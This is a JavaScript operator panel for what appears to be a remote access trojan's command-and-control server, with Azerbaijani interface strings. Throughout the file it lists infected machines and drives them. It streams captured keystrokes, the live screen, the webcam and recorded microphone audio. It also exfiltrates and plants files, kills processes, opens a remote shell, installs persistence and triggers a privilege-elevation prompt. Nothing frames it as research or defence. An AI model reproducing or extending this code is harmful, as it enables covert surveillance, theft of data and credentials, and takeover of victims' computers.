const socket = io({ transports: ["websocket", "polling"] });
const $ = (s) => document.querySelector(s);
const $$ = (s) => [...document.querySelectorAll(s)];

let agents = {}, selected = null, tab = "system";
let screenOn = false, camOn = false;
const waiters = new Map();

const uid = () => Math.random().toString(36).slice(2) + Date.now().toString(36);

function send(cmd, args, timeout = 15000) {
  return new Promise((resolve, reject) => {
    if (!selected) return reject(new Error("Klient secilmeyib"));
    const cmd_id = uid();
    const t = setTimeout(() => { waiters.delete(cmd_id); reject(new Error("Timeout")); }, timeout);
    waiters.set(cmd_id, { resolve, reject, t });
    socket.emit("cmd", { hwid: selected, cmd, args, cmd_id });
  });
}

socket.on("result", (d) => {
  const w = waiters.get(d.cmd_id);
  if (!w) return;
  clearTimeout(w.t); waiters.delete(d.cmd_id);
  d.ok ? w.resolve(d.data) : w.reject(new Error(d.error || "Xeta"));
});

function renderClients() {
  const q = $("#search").value.toLowerCase();
  const ul = $("#clients"); ul.innerHTML = "";
  const list = Object.values(agents)
    .filter(a => !q || (a.hostname || "").toLowerCase().includes(q))
    .sort((a, b) => b.online - a.online);
  $("#onlineCount").textContent = list.filter(a => a.online).length;
  for (const a of list) {
    const li = document.createElement("li");
    li.dataset.hwid = a.hwid;
    if (a.hwid === selected) li.classList.add("sel");
    li.innerHTML = `<div class="nm"><span class="st ${a.online ? "on" : ""}"></span>${a.hostname || "?"}</div>
                    <div class="os">${a.username || ""} - ${(a.os || "").slice(0, 20)}</div>`;
    li.onclick = () => select(a.hwid);
    ul.appendChild(li);
  }
}

socket.on("agents", (l) => { agents = {}; l.forEach(a => agents[a.hwid] = a); renderClients(); });
socket.on("agent_online", (a) => { agents[a.hwid] = { ...(agents[a.hwid] || {}), ...a, online: 1 }; renderClients(); });
socket.on("agent_offline", ({ hwid }) => { if (agents[hwid]) agents[hwid].online = 0; renderClients(); });
socket.on("agent_removed", ({ hwid }) => { delete agents[hwid]; if (selected === hwid) select(null); renderClients(); });
socket.on("keylog", ({ hwid, text }) => {
  if (hwid === selected && tab === "keylog") {
    const el = $("#keyOut"); el.textContent += text; el.scrollTop = el.scrollHeight;
  }
});
socket.on("frame", (d) => {
  if (d.hwid !== selected) return;
  (d.kind === "cam" ? $("#camImg") : $("#screenImg")).src = "data:image/jpeg;base64," + d.data;
});

async function select(hwid) {
  if (screenOn) stopScreen();
  if (camOn) stopCam();
  selected = hwid; renderClients();
  const a = agents[hwid];
  $("#selName").textContent = a ? a.hostname : "Klient secilmeyib";
  $("#selMeta").textContent = a ? `${a.username} - ${a.ip}` : "";
  $("#sysInfo tbody").innerHTML = ""; $("#fileList").innerHTML = "";
  $("#procList").innerHTML = ""; $("#shellOut").textContent = "";
  $("#keyOut").textContent = ""; $("#audioOut").innerHTML = "";
  $("#noteInput").value = a?.note || "";
  if (a && tab === "system") loadSysinfo();
  if (a && tab === "keylog") loadKeylog();
}

$("#tabs").onclick = (e) => {
  const b = e.target.closest("button[data-tab]"); if (!b) return;
  tab = b.dataset.tab;
  $$("#tabs button").forEach(x => x.classList.toggle("on", x === b));
  $$(".pane").forEach(p => p.classList.toggle("on", p.dataset.pane === tab));
  if (tab === "system") loadSysinfo();
  if (tab === "keylog") loadKeylog();
  if (tab === "files" && !$("#pathInput").value) $("#pathInput").value = "C:\\";
  if (tab === "procs") loadProcs();
};

async function loadSysinfo() {
  if (!selected) return;
  try {
    const d = await send("sysinfo");
    const tb = $("#sysInfo tbody"); tb.innerHTML = "";
    for (const [k, v] of Object.entries(d)) {
      const tr = document.createElement("tr");
      tr.innerHTML = `<th>${k}</th><td>${v}</td>`; tb.appendChild(tr);
    }
  } catch (e) { $("#sysInfo tbody").innerHTML = `<tr><td>${e.message}</td></tr>`; }
}

async function loadKeylog() {
  if (!selected) return;
  const r = await (await fetch(`/api/keylog/${selected}`)).json();
  $("#keyOut").textContent = r.map(x => x.text).join("");
  $("#keyOut").scrollTop = $("#keyOut").scrollHeight;
}

$("#btnNote").onclick = () => fetch(`/api/agent/${selected}/note`, {
  method: "POST", headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ note: $("#noteInput").value })
});
$("#btnMsg").onclick = async () => {
  const t = prompt("Mesaj:"); if (t) await send("msgbox", { text: t }).catch(e => alert(e.message));
};
$("#btnPersist").onclick = () => send("persist").then(() => alert("Quruldu")).catch(e => alert(e.message));
$("#btnElevate").onclick = () => send("elevate").then(() => alert("UAC gonderildi")).catch(e => alert(e.message));
$("#btnReboot").onclick = () => confirm("Reboot?") && send("reboot").catch(e => alert(e.message));
$("#btnShutdown").onclick = () => confirm("Shutdown?") && send("shutdown").catch(e => alert(e.message));
$("#btnUninstall").onclick = () => confirm("Silinsin?") && send("uninstall").catch(e => alert(e.message));

function stopScreen() { screenOn = false; if (selected) send("stream_stop", { kind: "screen" }).catch(() => {}); }
$("#btnScreenStart").onclick = async () => {
  screenOn = true;
  await send("stream_start", { kind: "screen", fps: +$("#fps").value, quality: +$("#quality").value, max_width: +$("#maxw").value }).catch(e => alert(e.message));
};
$("#btnScreenStop").onclick = stopScreen;
$("#btnShot").onclick = () => send("screenshot", { quality: 85 }, 20000)
  .then(b => $("#screenImg").src = "data:image/jpeg;base64," + b).catch(e => alert(e.message));

function stopCam() { camOn = false; if (selected) send("stream_stop", { kind: "cam" }).catch(() => {}); }
$("#btnCamShot").onclick = () => send("webcam_shot", { index: +$("#camIndex").value }, 20000)
  .then(b => $("#camImg").src = "data:image/jpeg;base64," + b).catch(e => alert(e.message));
$("#btnCamStart").onclick = async () => {
  camOn = true;
  await send("stream_start", { kind: "cam", fps: 8, quality: 65, index: +$("#camIndex").value }).catch(e => alert(e.message));
};
$("#btnCamStop").onclick = stopCam;

$("#btnListen").onclick = async () => {
  const b = $("#btnListen"); b.disabled = true; b.textContent = "Yazilir...";
  try {
    const sec = +$("#audioSec").value;
    const data = await send("audio_record", { seconds: sec }, (sec + 20) * 1000);
    const a = document.createElement("audio");
    a.controls = true; a.src = "data:audio/wav;base64," + data;
    $("#audioOut").prepend(a); a.play();
  } catch (e) { alert(e.message); }
  b.disabled = false; b.textContent = "Dinle";
};

const fmtSize = (n) => n < 1024 ? n + " B" : n < 1048576 ? (n / 1024).toFixed(1) + " KB" : (n / 1048576).toFixed(1) + " MB";

async function loadDir(path) {
  if (!selected) return;
  try {
    const items = await send("ls", { path });
    $("#pathInput").value = path;
    const tb = $("#fileList"); tb.innerHTML = "";
    if (path !== "::drives") {
      const up = document.createElement("tr");
      up.innerHTML = `<td class="name dir" colspan="4">..</td>`;
      up.onclick = () => loadDir(path.replace(/[\\/][^\\/]+[\\/]?$/, "") || "/");
      tb.appendChild(up);
    }
    for (const it of items) {
      const tr = document.createElement("tr");
      tr.innerHTML = `<td class="name ${it.dir ? "dir" : ""}">${it.name}</td>
                      <td>${it.dir ? "<DIR>" : fmtSize(it.size)}</td><td>${it.mtime}</td>
                      <td><button class="ghost dl">↓</button> <button class="ghost del">✕</button></td>`;
      const full = (path.endsWith("\\") || path.endsWith("/")) ? path + it.name : path + "/" + it.name;
      tr.querySelector(".name").onclick = () => { if (it.dir) loadDir(full); };
      tr.querySelector(".dl").onclick = () => download(full, it.name);
      tr.querySelector(".del").onclick = async () => {
        if (!confirm(`Silinsin: ${it.name}?`)) return;
        await send("rm", { path: full }).catch(e => alert(e.message)); loadDir(path);
      };
      tb.appendChild(tr);
    }
  } catch (e) { alert(e.message); }
}

$("#btnLs").onclick = () => loadDir($("#pathInput").value || "C:\\");
$("#pathInput").onkeydown = (e) => e.key === "Enter" && $("#btnLs").click();
$("#btnMkdir").onclick = async () => {
  const n = prompt("Qovluq adi:"); if (!n) return;
  const base = $("#pathInput").value;
  await send("mkdir", { path: base.replace(/[\\/]$/, "") + "/" + n }).catch(e => alert(e.message));
  loadDir(base);
};

async function download(path, name) {
  const cmd_id = uid(); const chunks = [];
  const done = new Promise((res, rej) => {
    const t = setTimeout(() => rej(new Error("Timeout")), 120000);
    waiters.set(cmd_id, { resolve: res, reject: rej, t });
  });
  const h = (d) => {
    if (d.cmd_id !== cmd_id) return;
    if (d.data) chunks.push(d.data);
    if (d.done) socket.off("file_chunk", h);
  };
  socket.on("file_chunk", h);
  socket.emit("cmd", { hwid: selected, cmd: "download", args: { path }, cmd_id });
  try {
    await done;
    const blob = new Blob(chunks.map(c => Uint8Array.from(atob(c), x => x.charCodeAt(0))));
    const a = document.createElement("a");
    a.href = URL.createObjectURL(blob); a.download = name; a.click();
    URL.revokeObjectURL(a.href);
  } catch (e) { alert(e.message); }
}

$("#uploadInput").onchange = async (e) => {
  const f = e.target.files[0]; if (!f || !selected) return;
  const dir = $("#pathInput").value.replace(/[\\/]$/, "");
  const prog = $("#upProgress"); prog.classList.remove("hidden");
  try {
    await send("upload_start", { path: dir + "/" + f.name, size: f.size });
    const CH = 512 * 1024;
    for (let o = 0; o < f.size; o += CH) {
      const buf = new Uint8Array(await f.slice(o, o + CH).arrayBuffer());
      let bin = ""; for (const b of buf) bin += String.fromCharCode(b);
      socket.emit("upload_chunk", { hwid: selected, data: btoa(bin) });
      prog.firstChild.style.width = ((o + CH) / f.size * 100) + "%";
    }
    await send("upload_end", {});
    setTimeout(() => prog.classList.add("hidden"), 600);
    loadDir(dir || "/");
  } catch (err) { alert(err.message); prog.classList.add("hidden"); }
  e.target.value = "";
};

async function loadProcs() {
  if (!selected) return;
  try {
    const l = await send("procs"); const tb = $("#procList"); tb.innerHTML = "";
    for (const p of l) {
      const tr = document.createElement("tr");
      tr.innerHTML = `<td>${p.pid}</td><td>${p.name}</td><td>${p.cpu}</td><td>${p.mem}</td><td><button class="ghost">kill</button></td>`;
      tr.querySelector("button").onclick = async () => {
        await send("kill", { pid: p.pid }).catch(e => alert(e.message)); loadProcs();
      };
      tb.appendChild(tr);
    }
  } catch (e) { alert(e.message); }
}
$("#btnProcs").onclick = loadProcs;

$("#btnShellStart").onclick = () => { $("#shellOut").textContent = ""; send("shell_start").catch(e => alert(e.message)); };
$("#shellIn").onkeydown = async (e) => {
  if (e.key !== "Enter" || !$("#shellIn").value.trim()) return;
  const c = $("#shellIn").value; $("#shellIn").value = "";
  $("#shellOut").textContent += `\n> ${c}\n`;
  try { await send("shell_run", { line: c }); } catch (err) { $("#shellOut").textContent += err.message + "\n"; }
};
socket.on("result", (d) => {
  if (d.cmd === "shell_out" && d.hwid === selected) {
    $("#shellOut").textContent += d.data; $("#shellOut").scrollTop = $("#shellOut").scrollHeight;
  }
});

$("#search").oninput = renderClients;
$("#btnRefresh").onclick = async () => {
  const l = await (await fetch("/api/agents")).json();
  agents = {}; l.forEach(a => agents[a.hwid] = a); renderClients();
};
$("#btnKeyClear").onclick = () => { $("#keyOut").textContent = ""; };